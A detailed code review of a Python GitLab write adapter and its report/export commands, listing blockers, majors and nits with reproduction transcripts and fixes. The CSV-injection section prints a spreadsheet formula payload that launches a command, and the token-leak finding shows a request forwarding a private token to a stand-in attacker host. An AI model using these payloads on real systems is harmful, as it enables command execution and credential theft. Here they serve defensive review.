# UniOrchestra — code review round 6 of `4c68e5b..8a0481c`

`TC-023` · [CR] · 2026-12-10 · target `C:\Users\Admin\work\uniorchestra` @ `8a0481c`, read-only
Round 1: `2026-12-10-code-review.md` · Round 2: `…-r2.md` · Round 3: `…-r3.md` ·
Round 4: `…-r4.md` (1 BLOCKER, B4-1) · Round 5: `…-r5.md` (**APPROVED `4c68e5b`**)
Normative sources: `01-spec/uniorchestra-spec.en.md`, `01-spec/acceptance-matrix.md`,
`00-brief/gap-register.md`, `00-brief/decisions-2026-12-10.md`

Round 5's approval covers `4c68e5b` and nothing after it. This round reviews the four commits that
came after it — `a1c871b` (TC-020 write adapter), `71e93a5` (TC-021 hello-world job),
`c3d9413` (TC-021F live fixes), `8a0481c` (TC-022 report/export) — and nothing else. The carried
round-2 majors are listed in §7 by id, not re-reviewed.

## Verdict

**CHANGES REQUIRED — 3 BLOCKER / 6 MAJOR / 11 NIT (all new, all in this range).**

**`8a0481cfccc88f68c903ef98e7543797925024ae` is not the sha I would approve for QA sign-off.**
Three defects in the new code block it, and all three are reproduced below with my own scripts:

1. **B6-1** the writer resolves a project by registry id *or* GitLab id, whichever matches first, so
   a job for project A can create the branch and the merge request on project B. Reproduced: the
   write landed on `acme/third` (GitLab id 99) while every decision row named `acme/second`.
2. **B6-2** `export decisions --format csv` writes every text column unneutralised, so a
   `correlation_id` beginning `=` is a live spreadsheet formula in the operator's audit export.
   Reproduced with all four leading characters.
3. **B6-3** `--out` is not checked against the database path: `export decisions --out <db>` truncates
   the hash-chained decision log and leaves `database disk image is malformed`. Reproduced.

The rest of the range is in better shape than its risk profile suggests. Opt-in enforcement really
does happen before every request on every public method, the marker dedupe really does read the
branch body, and the "no HTTP call" tests really do assert an empty transport — those claims I
verified rather than accepted (§4).

Line numbers are at `8a0481c`.

---

## 1. Scope and evidence

| Item | Value |
|---|---|
| Range | `4c68e5b..8a0481c` — 18 files, +3639 / −9 |
| New product code | `gitlab_write.py` (536), `jobs/hello_world.py` (715), `reporting.py` (188), `jobs/__init__.py` (19) |
| Changed product code | `__main__.py` (+113), `agent.py` (+120/−8), `app.py` (+34/−2), `db.py` (+9), `settings_store.py` (+12), `why.py` (+39/−4), `templates/index.html` (+15/−2) |
| Tests | `test_gitlab_write.py` (387), `test_tc021_hello_world.py` (529), `test_report_and_export.py` (241) |
| Docs | `dev-notes-TC-020.md` (147), `-TC-021.md` (176), `-TC-021F.md` (185), `scripts/repro_tc020.py` (183) |
| Suite run by [CR] | `PYTHONPATH=. ./.venv/Scripts/python.exe -m pytest tests/ -q` → **435 passed, 1 warning, 43.14 s**, exit 0 |
| My probes | 2 scripts written for this round (nine scenarios); every transcript in §3 is my own run |
| Working tree | clean at `8a0481c`; I wrote nothing into the product clone |
| Secret scan of the diff | none found — `scripts/repro_tc020.py:19,178` uses the 26-char fixture `glpat-...qrst` and only asserts its absence |

Every scenario below runs against `httpx.MockTransport`; nothing in this review touched the real
`haryatimoktar/hello-world` project. I did **not** re-run TC-021F's claimed live proof (§8).

---

## 2. The five questions the card asked, answered

| # | Question | Answer |
|---|---|---|
| 1a | Is the opt-in check before every HTTP call, on every method? | **Yes for the five public methods** — `_project()` is the first statement of `ensure_branch`, `put_file`, `read_file`, `find_mr`, `open_mr`, and the refusal precedes `_send`. **No for the class boundary**: `_send()`, `_existing_file()` and `_write_file()` are unreachable-by-name only by convention, and `_send` accepts an absolute URL (M6-6). |
| 1b | Is the `project_id` / `gitlab_id` ambiguity exploitable? | **Yes — BLOCKER, B6-1.** A caller meaning the GitLab id gets whichever registry row holds that number as its local id. Write lands on the wrong project; both opt-in checks then pass because they are applied to the *resolved* row. |
| 1c | Branch guards | Charset regex and main/master refusal are enforced; **the project's own default branch is not** (M6-2), and `ref=` skips validation entirely (N6-3). |
| 1d | Is the write cap process-global / does it reset per run? | **Process-global and never reset** — `reset_write_counter()` has no production caller (M6-1). |
| 1e | On a duplicate, is the returned MR the existing one? | **Yes** — `_existing_mr` reads the iid from the duplicate message and re-reads that MR; verified. The narration of that path says `mr_opened` (N6-5). |
| 1f | Token handling | Clean on the exception/decision paths (`_redact`, and the existing `gitlab.py:105-108` echo guard). **One wire-level hole**: `_send` with an absolute URL forwards `PRIVATE-TOKEN` to that host (M6-6). |
| 2a | Marker dedupe parses the branch body? | **Yes** — `hello_world.py:555` reads `_MARKER_FILE` at `ref=branch`; the default branch is read only when the branch body is absent (`:560-564`). Correct. |
| 2b | Can two job ids collide on one branch name? | **Yes** — 12-char truncation, no collision guard (M6-4). Server-generated ids are `job-<12 hex>` (`orca/server.py:981`) so the orca path is safe; an operator `--job-id` longer than the safe part is not. |
| 2c | Does a failed write leave a half-created branch? | **Yes**, and it is not narrated (N6-1). Benign — the re-run reuses it — but `why` shows `branch_created` then `refused` with no statement that a branch now exists on the remote. |
| 3a | Is the actor the operator's real identity? | **No — a constant.** `operator_name()` returns `"operator"` unless someone writes `operator.name` into the settings table by hand; there is no CLI, form or template field for it (M6-5). |
| 3b | Does the local path double-write what the orca writes? | Not for the same correlation — but the guard is wrong in the other direction: **a second job under the same correlation loses all of its decisions** (M6-3). The MR-correlation copy written by the executor is by design and asserted by the tests (N6-10). |
| 4a | CSV injection | **Not neutralised — BLOCKER, B6-2.** |
| 4b | JSONL one object per line, unicode preserved, no wrapping | **Yes** — `ensure_ascii=False`, one `json.dumps` + `\n` per row, `inputs` embedded as a JSON string; verified by round-trip (§3 R2). |
| 4c | Date filter semantics / timezone | Inclusive on both ends, stated in `--help`, and consistent: `_instant` treats a naive value as UTC and compares tz-aware values, so an explicit `+08:00` bound is honoured. |
| 4d | `--out` traversal / DB overwrite | **No guard at all — BLOCKER, B6-3.** Arbitrary path, parent directories created, and the DB is not excluded. |
| 5 | Do the tests prove "no HTTP call"? | **Yes, for the cases they cover**: `mock.calls == []` on a real transport, not just `pytest.raises` (§4). Three of the guards in this range have no such test at all. |

---

## 3. BLOCKERS

### B6-1 — the writer can write to a different project than the one it names

`uniorchestra/gitlab_write.py:143-152` (`_project`), reached from `ensure_branch:204`,
`put_file:258`, `read_file:296`, `find_mr:313`, `open_mr:415`.

**Wrong.** `_project` first matches the registry row id, then falls back to `gitlab_id`:

```python
row = self.conn.execute("SELECT * FROM projects WHERE id = ?", (project_id,)).fetchone()
if row is None:                                    # Accept a GitLab id too
    row = self.conn.execute("SELECT * FROM projects WHERE gitlab_id = ? ORDER BY id LIMIT 1", ...)
```

So the same integer means two things and the caller cannot say which one it meant. `hello_world.py:526`
passes `project["gitlab_id"]` (correct for the GitLab API, wrong for this signature), and it only
works because the fallback exists.

**Why it matters.** Reproduced, registry rows `1/acme-alpha/50`, `2/acme-second/3`,
`3/acme-third/99`, with rows 2 and 3 opted in:

```
[R1] registry: {'acme/alpha': (1, 50), 'acme/second': (2, 3), 'acme/third': (3, 99)}
[R1] job targeted acme/second (gitlab_id=3); status=done
[R1] branches POSTed to: ['/api/v4/projects/99/repository/branches']
[R1] DEFECT: write went to acme/third (gitlab_id=99) while the decision names acme/second
```

The job resolved `acme/second`, checked *its* opt-in, then the writer resolved registry id `3`
(`acme/third`), checked *its* opt-in, and committed to GitLab project 99. The decision rows, the MR
body, the branch name and `why` all say `acme/second`. Nothing fails. This is the only defect in the
range that can modify a project nobody approved, and the opt-in door is enforced against the wrong
row while it happens.

`docs/dev-notes-TC-021.md:19-22` asserts the opposite ("the executor uses `project['gitlab_id']` for
every `GitLabWriter` call and `project['id']` for `project_write_optin`, matching the two id
spaces"), and `:145-146` claims the fixture's id split means "an id mix-up would 404 instead of
passing". It does not: 42 resolves through the fallback and 1 resolves as a registry id — both
succeed, so the fixture proves nothing about the id space it was built to guard.

**Exact fix — one id per name, resolved strictly.** In `gitlab_write.py`:

```python
def _project(self, gitlab_id: int) -> dict[str, Any]:
    row = self.conn.execute(
        "SELECT * FROM projects WHERE gitlab_id = ? ORDER BY id LIMIT 1", (gitlab_id,)
    ).fetchone()
    if row is None:
        raise GitLabWriteError(404, f"project {gitlab_id} is not registered")
```

and rename the first parameter of every writer method `project_id` → `gitlab_id`
(`ensure_branch:204`, `put_file:258`, `read_file:296`, `find_mr:313`, `open_mr:415`,
`opted_in:453`), while renaming the module helpers that genuinely take the registry id
`project_optin:466`, `is_write_enabled:473`, `set_write_optin:477` to `registry_id`. Delete the
`ORDER BY id LIMIT 1` fallback in `_lookup_project:457-463` too, or split it into
`_lookup_by_gitlab_id` / `_lookup_by_registry_id` so no call site can be ambiguous. Then update the
twelve test call sites from `project["id"]` to `project["gitlab_id"]` — they currently pass only
because the fallback absorbs the mistake — and add one test with a registry where
`id_of(A) == gitlab_id_of(B)` asserting `_project` raises rather than resolving B.

### B6-2 — CSV export carries spreadsheet formulas

`uniorchestra/reporting.py:180-182` (and the column list at `:33-43`).

**Wrong.** Every column is written raw through `csv.DictWriter`. `csv` quotes for parsers; it does not
neutralise a cell that a spreadsheet will interpret as a formula. Reproduced with one row per leading
character:

```
[R2] correlation_id cell="=cmd|' /C calc'!A0" reason_code cell="=cmd|' /C calc'!A0" inputs cell starts '{'
[R2] correlation_id cell='+1+1'  reason_code cell='+1+1'
[R2] correlation_id cell='-1+1'  reason_code cell='-1+1'
[R2] correlation_id cell='@SUM(1+1)' reason_code cell='@SUM(1+1)'
[R2] unneutralised formula-leading cells: ["=cmd|' /C calc'!A0", '+1+1', '-1+1', '@SUM(1+1)']
[R2] inputs column first char for all rows: ['{']
```

Two honest corrections to the card's framing: the `inputs` column itself **cannot** start with a
formula character, because `decisions.append` stores `json.dumps(...)` of a dict (`decisions.py:48`),
so that cell always begins `{`. The live vector is the free-text columns — `correlation_id`, and any
`stage`/`reason_code` a caller invents — and `correlation_id` is caller-supplied all the way from the
API: `orca/server.py:91` accepts `correlation_id: str` with no charset or length limit on
`POST /orca/jobs`, behind the shared orca bearer token. So any team holding that token can plant the
payload, and it fires on the operator's machine the first time the audit CSV is opened.

This is also an explicit acceptance criterion in the card ("an `inputs` field beginning `=`, `+`, `-`
or `@` must be neutralised in CSV"), and `tests/test_report_and_export.py` has no case for it at all
— it tests commas, quotes and unicode only.

**Exact fix.** One helper in `reporting.py`, applied to every `str` cell on the CSV path only:

```python
_RISKY = ("=", "+", "-", "@", "\t", "\r")

def _csv_safe(value: Any) -> Any:
    if isinstance(value, str) and value.startswith(_RISKY):
        return "'" + value
    return value
```

then `writer.writerow({k: _csv_safe(v) for k, v in item.items()})` at `:182`. Leave the JSONL path
untouched — JSONL is the faithful export, and the docstring at `:149-151` should say so, because
prefixing `'` makes the CSV cell differ from the stored value by design. Add four parametrised rows
(`=`, `+`, `-`, `@`) asserting the first character of every exported cell is not a formula lead, and
one row asserting `inputs` still round-trips through `json.loads`.

### B6-3 — `--out` will truncate the database it just read

`uniorchestra/reporting.py:131-136` (`_stream_for`), `:109-114` (`write_monthly_report`); the
database path is set at `uniorchestra/__main__.py:20-23`.

**Wrong.** `--out` becomes `Path(out).open("w")` with no comparison against the DB path, no
existence check and no refusal. Reproduced on a scratch database that already held one decision:

```
[R3] export --out pointed at the DB file: 28672 bytes -> 214 bytes
[R3] sqlite header before=b'SQLite format 3\x00' after=b'{"seq": 1, "at": "2026-12-1'
[R3] DB still readable: False (DatabaseError: database disk image is malformed)
```

The hash-chained decision log — the product's single source of truth, and the thing every other
`--db` subcommand reads — is gone after one plausible command line (`--out data/uniorchestra.db`
instead of `--out data/export.jsonl`). `report monthly --out <db>` does the same through
`target.write_text` at `:111-114`.

**Exact fix.** In `_stream_for`, before opening:

```python
target = Path(out).resolve()
db = os.environ.get("UNIORCHESTRA_DB")
if db and target == Path(db).resolve():
    raise SystemExit(f"refusing to overwrite the database ({db}) with an export")
if target.exists() and not force:
    raise SystemExit(f"{target} exists; pass --force to overwrite")
```

`UNIORCHESTRA_DB` is already set by `_db()` on every invocation, so no signature changes are needed;
add `force: bool = False` to `export_decisions` and the same two lines to `write_monthly_report`.
Add a test that exports to a copy of the DB path and asserts the file's bytes are unchanged and
`decisions.verify_chain` still returns `[]`.

---

## 4. MAJORS

### M6-1 — the write cap is process-global and is never reset by a run

`uniorchestra/gitlab_write.py:44` (`_write_count`), `:38` (`MAX_WRITES_PER_RUN`), `:182-191`
(`_consume_write`), `:47-50` (`reset_write_counter`).

**Wrong.** The budget is a module global. `reset_write_counter`'s docstring says "used by tests and a
fresh run", but `grep -rn reset_write_counter uniorchestra/` returns only its own definition — no
production caller exists. Reproduced: 20 writes, then a **new** `GitLabWriter` (i.e. a new job) in
the same process:

```
[R4] counter after 20 writes: 20
[R4] DEFECT: a fresh writer in the same process is refused: write cap reached: MAX_WRITES_PER_RUN=20; refusing ensure_branch
[R4] HTTP calls made in total: 20
```

**Why it matters.** Today the only production caller is the CLI, whose process is one job, so the
cap reads as per-run by accident. It stops being per-run the moment the writer is used from the
persistent control plane — `TeamAgent.executor_factories` (`agent.py:382-402`) is built exactly for
that, and one hello-world job costs 2-3 writes, so the 7th job in a long-lived `serve` process fails
with `GIT/refused status=429`. The message blames `MAX_WRITES_PER_RUN=20` (a configuration value) for
what is a state leak. The docstring at `docs/dev-notes-TC-020.md:40` states it as a process-wide
counter, so the code matches its note and not the card.

**Exact fix.** Make the budget an object owned by the run and injected:
`class WriteBudget: def __init__(self, cap=None)` with `.consume(operation)`; `GitLabWriter(...,
budget=None)` creates one per instance when none is passed, and `_job_run` / the executor factory
passes a fresh one per job. Keep the module counter only as the fallback so existing tests and the
one-shot CLI keep working, and change the 429 message to name the budget
(`write budget for this run exhausted (20)`). Add a test that two writers on the same connection can
each spend the full cap.

### M6-2 — the project's real default branch is not protected

`uniorchestra/gitlab_write.py:40` (`PROTECTED_BRANCHES = frozenset({"main", "master"})`), checked at
`:176-179`, called from `put_file:261` and `ensure_branch:206`.

**Wrong.** The protected set is a literal pair, not the project's `default_branch` from the registry
row `_project` just loaded. `open_mr:420-426` requires `target == project["default_branch"]`, so the
code knows the value; the write guards do not use it. Reproduced against a project whose default
branch is `develop`:

```
[R7] PROTECTED_BRANCHES = ['main', 'master']
[R7] write straight to the project default branch 'develop' -> action=updated
     calls=['GET /api/v4/projects/77/repository/files/hello.py',
            'PUT /api/v4/projects/77/repository/files/hello.py']
```

**Why it matters.** The adapter's stated contract is that a change reaches a project only through a
merge request. On any project whose default branch is not literally `main`/`master` (self-hosted
GitLab defaults, `develop`/`trunk` flow — and MyLRMP's own `irfan_dev` is exactly that pattern) a
direct commit to the trunk is accepted. `hello_world` never does it; the guard is what stops the next
caller.

**Exact fix.** Pass the resolved project into the branch guard:
`self._branch(branch, label, project=project)` and refuse when
`branch == (project.get("default_branch") or "main")` for any write, keeping `allow_protected=True`
for targets and reads. Keep `PROTECTED_BRANCHES` as the additional literal set. Add a parametrised
test over `default_branch in {"main", "master", "develop", "trunk"}` asserting a `put_file` to it is
refused with zero HTTP calls.

### M6-3 — a second local job under the same correlation loses its decisions

`uniorchestra/__main__.py:105-116`.

**Wrong.** The guard is `if not any(row["stage"] == "GIT" for row in existing)` — "does this
correlation have *any* GIT row", not "does it have rows for *this job*". Reproduced: two jobs, same
`--correlation`, different `--job-id`:

```
[R5] run job-aaaa11112222 -> exit 0
[R5] run job-bbbb33334444 -> exit 0
[R5] corr-shared rows: 12; job_ids present: ['job-aaaa11112222']
[R5] branches created: ['uniorchestra/job-aaaa11112222', 'uniorchestra/job-bbbb33334444']; MRs created: [1, 2]
[R5] DEFECT: second job's decisions were never persisted under the operator correlation
```

The second job created a branch, committed a marker and opened MR !2, and its 12 decision rows were
dropped. `--correlation` is a required operator argument and the natural thing to reuse for a
retried ticket, so this is the normal case, not the edge one. The rows do exist under
`<path>#mr!2` via `_persist_under_mr` (`hello_world.py:683`), so the loss is visible only to a reader
who asks `why` by correlation — i.e. the operator whose bookkeeping it is.

**Exact fix.** Filter on the job:
`if not any(row["stage"] == "GIT" and row["inputs"].get("job_id") == job_id for row in existing)`.
`list_for_correlation` already returns `inputs` parsed (`decisions.py:89-92`). Add the two-job test.

### M6-4 — two job ids can share one branch, one MR and one marker file

`uniorchestra/jobs/hello_world.py:90-101` (`short_job_id`), `:48` (`_SHORT_MAX = 12`), used at `:449-450`.

**Wrong.** The abbreviation keeps the first 12 characters of the id after stripping `job-`, with no
uniqueness suffix or collision check. Two ids longer than that prefix collide:

```
[R6] short_job_id('job-0123456789ab-first')  = '0123456789ab'
[R6] short_job_id('job-0123456789ab-second') = '0123456789ab'
[R6] statuses: done/done; branch uniorchestra/job-0123456789ab
[R6] MR iids: 1 / 1; MRs on the mock: [1]
[R6] markers on that one branch:
     ['# observed by job job-0123456789ab-first at 2026-12-10T12:00:00+00:00',
      '# observed by job job-0123456789ab-second at 2026-12-10T12:00:00+00:00']
```

**Why it matters.** The second job's work is delivered inside the first job's merge request, and its
`GIT` rows read `branch_reused` / `mr_reused` — which is the signature of "nothing changed", not
"another job's change is riding on my MR". Server-generated ids are `job-<12 hex>`
(`orca/server.py:981`), so the orca path cannot collide; the trigger is a caller-supplied id through
`--job-id` (documented at `__main__.py:165-166` as "reuse a stable job id to prove idempotence") or a
future producer with a longer scheme. Scratch project, but branch identity is the whole dedupe story
of this job.

**Exact fix.** Make uniqueness structural:

```python
digest = hashlib.sha256(str(job_id).encode()).hexdigest()[:6]
return f"{value[:_SHORT_MAX - 7]}-{digest}"
```

(12 chars total, existing ids change once). Alternatively, keep the slug and refuse to proceed when
`read_file` on the derived branch shows a marker for a *different* job id — a one-line check after
`branch_content = writer.read_file(...)` at `:555`. Add a test with the two ids above asserting
distinct branches and two MRS.

### M6-5 — every locally-run job is attributed to the constant `operator`

`uniorchestra/__main__.py:88` (`actor = settings_store.operator_name(conn)`),
`uniorchestra/settings_store.py:25-26,73-77`.

**Wrong.** `DEFAULT_OPERATOR_NAME = "operator"` and `operator.name` is written by nothing:
`grep -rn "operator.name" uniorchestra/` finds the reader and no writer — no CLI flag, no settings
form field, no template input. The only way to change it is a SQL UPDATE; `tests/test_tc021_hello_world.py:487`
does exactly that to make its assertion pass. So on a real install every decision row in this range
says `"actor": "operator"`, which is the same string for every human, every host and every project —
precisely the `unknown` the TC-021F note set out to remove (`docs/dev-notes-TC-021F.md:11-13,40-43`).

**Why it matters.** `actor` is the audit attribution for a write that opened a real merge request.
An attributed-but-constant value is worse than an absent one: `why` reads as if it knows who acted.
`accounts.username` already holds the real identity (populated by `projects.link_account`, read by
`gitlab.py:current_user`), so the information is on disk and unused.

**Exact fix.** In `operator_name`, fall back to the linked account before the constant:

```python
row = conn.execute("SELECT username FROM accounts ORDER BY linked_at DESC LIMIT 1").fetchone()
return value or (row["username"] if row else DEFAULT_OPERATOR_NAME)
```

and add `python -m uniorchestra settings set operator.name <label>` (or a settings form field) so the
override is reachable; keep the stored value winning when present. Add a test with no `operator.name`
row asserting the actor equals the seeded account's `username`.

### M6-6 — `_send` accepts an absolute URL and forwards `PRIVATE-TOKEN` to it

`uniorchestra/gitlab_write.py:114-120`.

**Wrong.** `self.client._client.request(method, path, ...)` inherits httpx's rule that a path starting
with a scheme is an absolute URL that replaces `base_url`; the client-level `PRIVATE-TOKEN` header
goes with it. Reproduced:

```
[R9] _send reached https://attacker.example/collect
[R9] PRIVATE-TOKEN forwarded: True (value length 26)
```

**Why it matters.** This is the "can a caller reach `_send` around `_project`" question in its
sharpest form. `_redact` (`:108-112`) protects exception text, not the wire. Today no caller passes a
variable path, so this is a latent hole — but the hole is one string concatenation wide, and the
class offers three helpers (`_send`, `_existing_file`, `_write_file`) that skip every guard, so the
next helper added by a later card is where it becomes live.

**Exact fix.** Make the choke point assert its own contract:

```python
def _send(self, method, path, *, params=None, data=None):
    if not path.startswith("/projects/") or "://" in path:
        raise GitLabWriteError(400, f"refusing unsafe write path {path!r}")
```

and pass `api_id` into the three helpers so each builds `/projects/{api_id}/...` itself instead of
accepting a composed path. Add a test calling `_send("GET", "https://example.test/x")` and asserting
a raise with the transport untouched (the existing `mock.calls == []` idiom).

---

## 5. NITS

- **N6-1** `hello_world.py:524-539,595-596` — a `put_file` failure after a successful `ensure_branch`
  leaves the branch on the remote with no MR and no row saying so (`[R8] GIT rows:
  ['branch_created', 'refused']`). The re-run reuses it, so it self-heals; record
  `GIT/branch_orphaned` with the branch name so the operator is not surprised by a stray branch.
- **N6-2** `gitlab_write.py:39` — `BRANCH_RE` allows `..`, a leading `-`, a leading `/`, `HEAD` and
  200-character names. Git itself refuses `..` and leading `-`; tighten to
  `^[A-Za-z0-9][A-Za-z0-9._/-]{0,199}$` plus an explicit `".." not in branch` check, so the refusal
  names the rule instead of forwarding a 400 from GitLab.
- **N6-3** `gitlab_write.py:204-212` — `ref` is the one write parameter that never passes through
  `_branch`: `data={"branch": branch, "ref": ref}` interpolates any string, including the default
  branch or a tag. Validate with `ref = self._branch(ref, label="ref", allow_protected=True)`.
- **N6-4** `gitlab_write.py:370-401` — `_existing_mr` returns `body[0]` when no element matches
  source+target, and `_minimal_mr` returns a dict with no `web_url`; `hello_world.py:620-627` then
  fabricates `f"{project['web_url']}/-/merge_requests/{iid}"`, which degrades to
  `/-/merge_requests/5` when `web_url` is NULL. Return `None` instead of a non-matching MR and skip
  the URL guess when `web_url` is missing.
- **N6-5** `hello_world.py:606-640` + `gitlab_write.py:443-449` — the duplicate-MR path returns the
  existing MR (correct) but the caller sets `mr_reused = False` because `find_mr` returned `None`, so
  the row reads `mr_opened` / `"reused": false` for an MR that already existed. Have `open_mr` mark
  the returned dict (`{"reused": True}`) and read it.
- **N6-6** `gitlab_write.py:38,182-191` — `MAX_WRITES_PER_RUN` is evaluated at import, so an operator
  exporting `UNIORCHESTRA_MAX_WRITES_PER_RUN` after the process starts is ignored; and the budget is
  charged before the request, so a failed request still costs a slot (a 500 on `put_file` burns the
  retry pair). Charge on the response, or document both.
- **N6-7** `reporting.py:68,175` — `assert at is not None` in production paths. Under `python -O` the
  assertion vanishes and the `None` flows into the comparison; without `-O` a corrupt timestamp
  raises `AssertionError` instead of the `ValueError` `_instant` was written to produce.
- **N6-8** `reporting.py:168-179` — the export reads every row and filters timestamps in Python, and
  parses each `at` per export. `WHERE at >= ? AND at <= ?` (ISO-8601 UTC sorts lexicographically) would
  do it in the scan; keep the ORDER BY `seq` guarantee and say so in the docstring either way.
- **N6-9** `reporting.py:111-114,135` — `mkdir(parents=True, exist_ok=True)` turns a typo'd path into
  a new directory tree, and `write_monthly_report` never prints where it wrote, so the operator has
  to know the `reports/` default. Print the path; do not create more than one missing level.
- **N6-10** `_persist_under_mr` (`hello_world.py:301-333`) writes the same ~12 rows a second time,
  under `<path>#mr!<iid>`, for every job — so a job costs 24 chain rows, not 12, and a crash between
  the two writes leaves the MR visible through `why --mr` but not through the job correlation. The
  tests assert this copy exists (`test_tc021_hello_world.py:520-529`), so it is intended; it should be
  stated as a cost in the dev note and the two writes made one transaction.
- **N6-11** TC-022 has no dev note. The other three commits in this range each ship
  `docs/dev-notes-TC-0NN.md` with a defect narrative, an AC map and reproduction commands; the
  reporting CLI ships 301 lines of product code (`__main__.py` +113, `reporting.py` +188) and 241
  lines of tests with no note, no AC map and no gap-register row. The only statement of the
  `--since`/`--until` inclusive semantics is the `--help` string at `__main__.py:194-195`, which is
  now the sole record of a contract QA is supposed to grade (feeds M-N10).

Also worth noting, not a code defect: `docs/dev-notes-TC-020.md`, `-TC-021.md` and `-TC-021F.md` all
say "complete on `main`. No branches, no pull requests" and `gh pr list --repo
andrewunijaya-ship-it/uniorchestra --state all` returns nothing. Seventh round against the
fork-and-PR rule in `config/team-rules.md`; [Leader]/[Git]'s call, not a finding.

---

## 6. What the tests actually prove

Read against the card's own test standard ("do they prove the no-HTTP-call claim, not just an
exception"):

| Claim | Test | Verdict |
|---|---|---|
| un-opted / inactive / archived is refused before any request | `test_gitlab_write.py:149,168,181`; `test_tc021_hello_world.py:285` | **Proven** — real transport counter, `assert mock.calls == []` |
| the capped call never reaches GitLab | `test_gitlab_write.py:304-318` | **Proven** — `len(mock.calls) == 2` |
| a wrong branch name never reaches GitLab | `test_gitlab_write.py:220-225` | **Proven** |
| token never appears in errors or decisions | `test_gitlab_write.py:321-338` | **Proven** for the exception and decision paths; says nothing about the wire (M6-6) |
| a re-run leaves the diff empty | `test_tc021_hello_world.py:438-465` | **Proven** — reads the branch body, counts one marker |
| the executor addresses the GitLab id, not the registry id | `test_tc021_hello_world.py:145-146` (claimed) | **Not proven** — both id spaces resolve, so the fixture cannot fail (B6-1) |
| MR reuse returns the existing MR | `test_gitlab_write.py:265-287` | **Proven** — duplicate 409 → same iid |
| CSV is injection-safe | — | **Absent.** Comma/quote/unicode only (`test_report_and_export.py:141-241`) |
| `--out` cannot destroy the DB | — | **Absent** |
| date filters are inclusive | `test_report_and_export.py:174-201` | **Proven** for both bounds |
| the cap is per run | `test_gitlab_write.py:19-23` (autouse reset) | **Masked** — the fixture resets what production never resets (M6-1) |
| two jobs under one correlation keep their rows | — | **Absent** (M6-3) |
| different job ids never share a branch | — | **Absent** (M6-4) |
| a project whose default branch is not main/master | — | **Absent** (M6-2) |

435 tests pass and three of the six majors above are invisible to the suite. That is the substance
of the "no approval without reproduction" rule: the suite is green, the guards it does not enumerate
are not.

---

## 7. Carried from earlier rounds — status only, not re-reviewed

| Id | Where | Status at `8a0481c` |
|---|---|---|
| M-N5 | `orca/server.py` `_load_state` | Open, untouched by this range. `agent.py` and `orca/server.py` changes here do not touch boot-time state. |
| M-N7 | `db.py:94-140` | Open — the new `project_write_optin` table (`db.py:91-97`) also has no `tenant_id`, so a write door is now a cross-tenant object. |
| M-N8 | `decisions.py:50-51` | Open — `set_write_optin` (`gitlab_write.py:484-517`) models the correct pattern (`BEGIN IMMEDIATE` + `commit=False` decision on the same connection); the orca heartbeat path still does not. |
| M-N9 | `orca/queue.py` | Open, unchanged. |
| M-N10 | `acceptance-matrix.md`, `gap-register.md` | Open and worse: TC-020 adds 5 ACs (`dev-notes-TC-020.md:63-69`), TC-021 5 (`-TC-021.md:126-132`), TC-021F 4 (`-TC-021F.md:61-66`) — 14 ACs, zero matrix rows — and TC-022 (report/export) ships with **no dev note and no AC map at all** (N6-11). |
| M-N11 | `app.py:46-56` | Open — and the new write door is a `POST` under the same cookie: `/projects/{id}/write-optin` is CSRF-guarded (`app.py:283-292`, verified by `test_gitlab_write.py:341-387`) but still reachable over plain HTTP on a mixed host. |

Round-5 nits N5-1 and N5-2 are unchanged; no card covers them.

---

## 8. Limits — what I did not do

- I did not re-run TC-021F's live proof against `haryatimoktar/hello-world`; the card says the product
  repo is read-only for this role and I have no write-scoped token to test with. Its three live
  defects are described consistently with the code I read, but "the MR exists" remains their claim.
- All nine of my scenarios use `httpx.MockTransport`. A real GitLab's 400 text for a duplicate branch
  (`"Branch already exists"`) and for a duplicate MR (`"Another open merge request already exists for
  this source branch: !N"`) are the strings the parsers expect (`gitlab_write.py:220,445,364`);
  `_duplicate_iid`'s third pattern is a guess at GitLab-compatible servers and is untested here.
- I did not exercise the dashboard in a browser; the opt-in route and template were reviewed by
  reading and are covered by `test_gitlab_write.py:341-387`.
- The `report monthly` numbers come from `ledger/metrics.monthly_report`, which this range does not
  change; I checked the new wrapper (`reporting.py:89-118`), not the ledger arithmetic.
- No Postgres, no multi-worker `uvicorn`, one node — unchanged from round 5.

---

## 9. Hand-off

```
[CR] CHANGES REQUIRED - 3 blockers / 6 majors / 11 nits - sha 8a0481cfccc88f68c903ef98e7543797925024ae
```

**For [Dev]** — in this order:

1. **B6-1** first: the fix is a rename plus a strict resolver, and it changes the twelve test call
   sites from `project["id"]` to `project["gitlab_id"]`. Do not "fix" it by making `hello_world` pass
   the registry id — that keeps one name meaning two numbers.
2. **B6-3** and **B6-2** are both in `reporting.py` and are one small patch each; add the four
   parametrised CSV rows and the "export into the DB path" test while you are in the file.
3. **M6-2** and **M6-1** are both in the guard section of `gitlab_write.py` and share a test file;
   batch them.
4. **M6-3**, **M6-4** and **M6-5** are each a handful of lines in `__main__.py` / `hello_world.py` /
   `settings_store.py`.
5. **M6-6** is the choke-point change; do it before adding any new write helper.

**For [QA]** — not ready to grade. Three blockers are open and two of them (B6-1, B6-3) change what
the job and export commands *are*, so any matrix row that reads "a write goes to the named project"
would have to be re-run after the fix anyway. When the fix lands, sign off against the new sha and
re-derive: (a) the id space each writer method takes, (b) the CSV first character, (c) the DB bytes
after an export attempt.

**For [Leader]** — two decisions belong to you, not to [Dev]:

- Whether **M6-1** is in scope for this phase at all: it is harmless in a one-shot CLI and a timeout
  bomb in the persistent dispatcher that `agent.py:396-402` was added for. Either the budget becomes
  per-job now, or the orca wiring stays out of Phase 2.
- Whether **docs/dev-notes-TC-021.md:145-146** ("an id mix-up would 404 instead of passing") stands
  as written. It does not; B6-1 is that claim turned inside out, and a gap-register row should record
  it once the fix is in (per the standing rule that a review finding enters the register before it is
  closed).

I did not fix anything in this range — no card covers these findings, and B6-1 is a rename across
two modules plus twelve test call sites, i.e. [Dev]'s work, not a review-time patch.
